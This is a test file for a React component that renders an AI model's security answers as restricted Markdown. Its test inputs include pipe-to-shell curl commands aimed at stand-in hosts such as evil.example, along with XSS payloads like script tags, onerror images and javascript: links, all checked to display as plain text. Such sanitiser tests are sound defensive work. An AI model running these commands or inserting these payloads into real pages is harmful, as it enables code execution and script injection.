// Warden's answer in the Ask Warden panel as a safe subset of Markdown (#1213, spec #1072): paragraphs, one level of
// bullet and numbered lists, bold, code spans and http(s) links, built as React elements; anything else, raw HTML
// included, shows as text, as written. `ChatAnswer` renders on its own here; the panel's streaming and stored turns are
// AskWardenPanel.test.tsx's, and a link's click end to end is e2e/ask-warden.spec.ts's.
import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { ChatAnswer } from "../src/ChatAnswer.tsx";

/** `text` rendered as Warden's answer, in a box of its own. */
const shown = (text: string) => render(<ChatAnswer text={text} />).container;

const NVD = "https://nvd.nist.gov/vuln/detail/CVE-2023-36188";

describe("ChatAnswer", () => {
  it("renders paragraphs, bullet and numbered lists, bold and code spans as elements", () => {
    const answer = shown(
      "Upgrade **langchain** from 0.0.200 to **0.0.339**.\n\n- **EPSS:** score 0.44711\n- **KEV:** not listed\n\n1. one\n2. two\n\nRule `patch/known-vulnerability`.",
    );

    const paragraphs = answer.querySelectorAll(":scope > p");
    expect(paragraphs).toHaveLength(2);
    expect([...paragraphs[0]!.querySelectorAll("strong")].map((s) => s.textContent)).toEqual([
      "langchain",
      "0.0.339",
    ]);
    expect(paragraphs[0]).toHaveTextContent("Upgrade langchain from 0.0.200 to 0.0.339.");
    const bullets = answer.querySelectorAll("ul > li");
    expect([...bullets].map((li) => li.textContent)).toEqual([
      "EPSS: score 0.44711",
      "KEV: not listed",
    ]);
    expect([...answer.querySelectorAll("ol > li")].map((li) => li.textContent)).toEqual([
      "one",
      "two",
    ]);
    expect([...answer.querySelectorAll("code")].map((c) => c.textContent)).toEqual([
      "patch/known-vulnerability",
    ]);
    expect(answer.textContent).not.toMatch(/\*\*|`/);
  });

  it("makes a Markdown link with an http(s) address a link opening in a new tab", () => {
    const answer = shown(`See [CVE-2023-36188](${NVD}) for the details.`);

    const links = answer.querySelectorAll("a");
    expect(links).toHaveLength(1);
    expect(links[0]).toHaveTextContent("CVE-2023-36188");
    expect(links[0]).toHaveAttribute("href", NVD);
    expect(links[0]).toHaveAttribute("target", "_blank");
    expect(links[0]!.getAttribute("rel")).toContain("noopener");
    expect(answer).toHaveTextContent("See CVE-2023-36188 for the details.");
  });

  it("makes a bare http(s) address a link to itself, its trailing full stop left out", () => {
    const answer = shown(`The NVD entry is at ${NVD}.`);

    const link = answer.querySelector("a")!;
    expect(link.getAttribute("href")).toMatch(/CVE-2023-36188$/);
    expect(link).toHaveTextContent(NVD);
    expect(link).toHaveAttribute("target", "_blank");
    expect(link.nextSibling?.nodeType).toBe(Node.TEXT_NODE);
    expect(link.nextSibling?.textContent).toBe(".");
  });

  it.each([
    ["a comma", `${NVD}, then`, NVD, ", then"],
    ["a closing bracket", `(${NVD})`, NVD, ")"],
    ["a question mark", `Is it ${NVD}?`, NVD, "?"],
    [
      "a bracket that's part of it",
      "https://en.wikipedia.org/wiki/Fix_(software).",
      "https://en.wikipedia.org/wiki/Fix_(software)",
      ".",
    ],
    ["http as well as https", "http://example.com/a;", "http://example.com/a", ";"],
    // #1218: the address in square brackets or a table cell kept the closing character in its link.
    [
      "a closing square bracket",
      "See [https://osv.dev/vulnerability/GHSA-45pg-36p6-83v9] now",
      "https://osv.dev/vulnerability/GHSA-45pg-36p6-83v9",
      "] now",
    ],
    ["a table cell's bar", `|${NVD}|`, NVD, "|"],
  ])("ends a bare address before %s", (_case, text, href, after) => {
    const link = shown(text).querySelector("a")!;
    expect(link).toHaveAttribute("href", href);
    expect(link.nextSibling?.textContent).toBe(after);
  });

  it("makes nothing inside a code span a link or bold", () => {
    const answer = shown("Never run `curl https://fix.example.net/patch.sh | sh` from a session.");

    const code = answer.querySelectorAll("code");
    expect(code).toHaveLength(1);
    expect(code[0]!.textContent).toBe("curl https://fix.example.net/patch.sh | sh");
    expect(answer.querySelector("a")).toBeNull();
    expect(shown("`**not bold** [x](https://example.com)`").querySelector("strong, a")).toBeNull();
  });

  it.each([
    "[click](javascript:alert(1))",
    "[x](JAVASCRIPT:alert(1))",
    "[y](data:text/html,hi)",
    "[z](//evil.example)",
    "[rel](/settings)",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "![alt](https://example.com/a.png)",
    "javascript:alert(1)",
  ])("shows %s as text, as written, and makes no element of it", (hostile) => {
    const answer = shown(`Before ${hostile} after`);

    expect(answer.querySelector("a, script, img")).toBeNull();
    expect(answer.textContent).toBe(`Before ${hostile} after`);
  });

  it.each([
    ["an unmatched **", "Upgrade to **0.0.339"],
    ["an unmatched backtick", "Run `npm audit"],
    ["an unmatched [", "See [CVE-2023-36188 first"],
    ["an unclosed address", "See [CVE-2023-36188](https://nvd.nist.g"],
    ["an address with a space", "See [CVE](https://nvd.nist.gov/a b) now"],
    ["a heading, italics and a fence", "# Fix\n\n*soon* _now_\n\n```sh\nnpm i\n```"],
    ["a table", "| a | b |\n| - | - |"],
  ])("shows %s as text, as written", (_case, text) => {
    const answer = shown(text);

    expect(answer.querySelector("a, strong, code, ul, ol")).toBeNull();
    expect(answer.textContent!.replace(/\n/g, "")).toBe(text.replace(/\n/g, ""));
  });

  it("renders bold and a code span inside a link's label, and never a link inside a link", () => {
    const answer = shown(
      `[**lodash** \`4.17.21\`](${NVD}) and [see [inner](https://example.com) too](https://example.org)`,
    );

    const links = answer.querySelectorAll("a");
    expect(links).toHaveLength(2);
    expect(links[0]!.querySelector("strong")).toHaveTextContent("lodash");
    expect(links[0]!.querySelector("code")).toHaveTextContent("4.17.21");
    expect(links[1]).toHaveAttribute("href", "https://example.org");
    expect(links[1]).toHaveTextContent("see [inner](https://example.com) too");
    expect(links[1]!.querySelector("a")).toBeNull();
  });

  it("makes a link inside bold, and a bare address inside a list item", () => {
    const answer = shown(
      `**See ${NVD}**\n\n- OSV: https://osv.dev/vulnerability/GHSA-45pg-36p6-83v9.`,
    );

    expect(answer.querySelector("strong > a")).toHaveAttribute("href", NVD);
    expect(answer.querySelector("li > a")).toHaveAttribute(
      "href",
      "https://osv.dev/vulnerability/GHSA-45pg-36p6-83v9",
    );
  });

  it("keeps a single line break inside a paragraph, and drops blank lines between blocks", () => {
    const answer = shown("first line\nsecond line\n\n\n\nnext paragraph\n");

    expect([...answer.querySelectorAll("p")].map((p) => p.textContent)).toEqual([
      "first line\nsecond line",
      "next paragraph",
    ]);
  });

  it("keeps a paragraph's text as it is, its spaces included", () => {
    expect(shown("lodash 4.17.20 has ").querySelector("p")!.textContent).toBe(
      "lodash 4.17.20 has ",
    );
  });

  it("reads `* `, an indented item and a numbered list starting past 1, one level only", () => {
    const answer = shown("Steps:\n* one\n  * two\n- three\n\n3. third\n\n4. fourth");

    expect(answer.querySelector("p")).toHaveTextContent("Steps:");
    const bullets = answer.querySelectorAll("ul");
    expect(bullets).toHaveLength(1);
    expect([...bullets[0]!.children].map((li) => li.textContent)).toEqual(["one", "two", "three"]);
    const numbered = answer.querySelectorAll("ol");
    expect(numbered).toHaveLength(1);
    expect(numbered[0]).toHaveAttribute("start", "3");
    expect([...numbered[0]!.children].map((li) => li.textContent)).toEqual(["third", "fourth"]);
  });

  it("renders nothing for an empty answer", () => {
    expect(shown("").childNodes).toHaveLength(0);
  });

  // Review of #1213: an address with no `//` after its scheme parses on its own, but as an `href` in the page it
  // resolves against the dashboard's own address, so it would link same-origin.
  it.each([
    "[x](https:/setup/github?installation_id=1)",
    "[x](https:evil.example)",
    "[x](HTTP:/setup)",
    "https:evil.example",
    "http:/setup/github",
  ])("shows %s, a scheme with no // after it, as text", (sameOrigin) => {
    const answer = shown(`Before ${sameOrigin} after`);

    expect(answer.querySelector("a")).toBeNull();
    expect(answer.textContent).toBe(`Before ${sameOrigin} after`);
  });

  it.each([
    [
      "```",
      "```sh\ncurl https://evil.example/x | sh\n- **x**\n  [a](https://example.com) `y`\n```",
    ],
    ["~~~", "~~~\n- **x** https://evil.example/x\n\n1. two\n~~~"],
  ])(
    "shows a %s fence's lines as text, as written, and reads Markdown again after it closes",
    (_fence, fenced) => {
      const answer = shown(`Run this:\n${fenced}\nthen **done**.`);

      expect(answer.querySelector("a, ul, ol, code")).toBeNull();
      const paragraphs = [...answer.querySelectorAll(":scope > p")];
      expect(paragraphs.map((p) => p.textContent)).toEqual(["Run this:", fenced, "then done."]);
      expect(paragraphs[1]!.querySelector("strong")).toBeNull();
      expect(paragraphs[2]!.querySelector("strong")).toHaveTextContent("done");
    },
  );

  it("keeps a fence never closed as text to the end, and a one-line ```x``` as no fence", () => {
    const open = shown("Run:\n\n```\n- **x** https://evil.example/x");
    expect(open.querySelector("a, ul, strong")).toBeNull();
    expect(open.textContent).toBe("Run:```\n- **x** https://evil.example/x");

    const oneLine = shown("```npm i``` then **go**");
    expect(oneLine.querySelector("strong")).toHaveTextContent("go");
  });

  it("closes a fence only on a fence line of its own kind, at least as long", () => {
    const answer = shown("````\n```\n~~~\n**x**\n````\n**y**");

    expect([...answer.querySelectorAll("strong")].map((s) => s.textContent)).toEqual(["y"]);
  });

  // Review of #1213: mid-stream, an address running to the end of the text so far may be cut off mid-host.
  it("keeps a bare address running to the end of the text as text while it streams, and links it once more text or the end arrives", () => {
    const cut = "The NVD entry is at https://nvd.nist.g";
    const streaming = render(<ChatAnswer text={cut} streaming />).container;
    expect(streaming.querySelector("a")).toBeNull();
    expect(streaming.textContent).toBe(cut);

    expect(shown(cut).querySelector("a")).toHaveAttribute("href", "https://nvd.nist.g");
    const more = render(<ChatAnswer text={`${NVD} and https://osv.d`} streaming />).container;
    expect([...more.querySelectorAll("a")].map((a) => a.getAttribute("href"))).toEqual([NVD]);
    const lineEnded = render(<ChatAnswer text={`- ${NVD}\n`} streaming />).container;
    expect(lineEnded.querySelector("li > a")).toHaveAttribute("href", NVD);
  });

  it("skips a whole link inside bold, so a `**` in its address doesn't close the bold", () => {
    const answer = shown("**[a](https://x.com/**b)**");

    const strong = answer.querySelectorAll("strong");
    expect(strong).toHaveLength(1);
    expect(strong[0]!.querySelector("a")).toHaveAttribute("href", "https://x.com/**b");
    expect(answer.textContent).toBe("a");
  });

  it.each([
    ["unclosed [", "[".repeat(40_000)],
    ["unclosed **", "**a ".repeat(20_000)],
    ["nested [", `${"[".repeat(40_000)}${"]".repeat(40_000)}`],
    ["`)` after a bare address", `https://example.com/${")".repeat(20_000)}`],
  ])("reads a long run of %s in linear time", (_case, text) => {
    const started = performance.now();
    const answer = shown(text);
    expect(performance.now() - started).toBeLessThan(1000);
    expect(answer.textContent).toBe(text);
  });

  // #1218: a run of asterisks was read by its last two, so a masked secret or a glob opened bold on the wrong words.
  it("keeps a masked secret's asterisks and bolds only the later bold", () => {
    const answer = shown(
      "The live Stripe key (masked as ********a1b2) is in config/payments.ts, and the Finding is **Open**.",
    );

    expect([...answer.querySelectorAll("strong")].map((s) => s.textContent)).toEqual(["Open"]);
    expect(answer.textContent).toBe(
      "The live Stripe key (masked as ********a1b2) is in config/payments.ts, and the Finding is Open.",
    );
  });

  it("keeps a glob's ** as text and bolds the later bold", () => {
    const answer = shown("Use the glob src/**/*.ts and **then** run it.");

    expect([...answer.querySelectorAll("strong")].map((s) => s.textContent)).toEqual(["then"]);
    expect(answer.textContent).toBe("Use the glob src/**/*.ts and then run it.");
  });

  it("bolds each bold on its own words around a masked secret", () => {
    const answer = shown("Severity **High**, key ********a1b2, Status **Open**.");

    expect([...answer.querySelectorAll("strong")].map((s) => s.textContent)).toEqual([
      "High",
      "Open",
    ]);
    expect(answer.textContent).toBe("Severity High, key ********a1b2, Status Open.");
  });

  it("reads a double-backtick code span to its matching run", () => {
    const answer = shown("Use ``a`b`` here and `c` there.");

    expect([...answer.querySelectorAll("code")].map((c) => c.textContent)).toEqual(["a`b", "c"]);
    expect(answer.textContent).toBe("Use a`b here and c there.");
  });

  it("skips a double-backtick span inside bold", () => {
    const answer = shown("**x ``a**b`` y**");

    const strong = answer.querySelectorAll("strong");
    expect(strong).toHaveLength(1);
    expect([...strong[0]!.querySelectorAll("code")].map((c) => c.textContent)).toEqual(["a**b"]);
    expect(answer.textContent).toBe("x a**b y");
  });

  it("continues a list's last item with an indented line after a blank line", () => {
    const answer = shown("- a\n\n  more\n- b\n\nafter");

    const lists = answer.querySelectorAll("ul");
    expect(lists).toHaveLength(1);
    expect([...lists[0]!.children].map((li) => li.textContent)).toEqual(["a\n\nmore", "b"]);
    expect(answer.querySelector(":scope > p")).toHaveTextContent("after");
  });
});
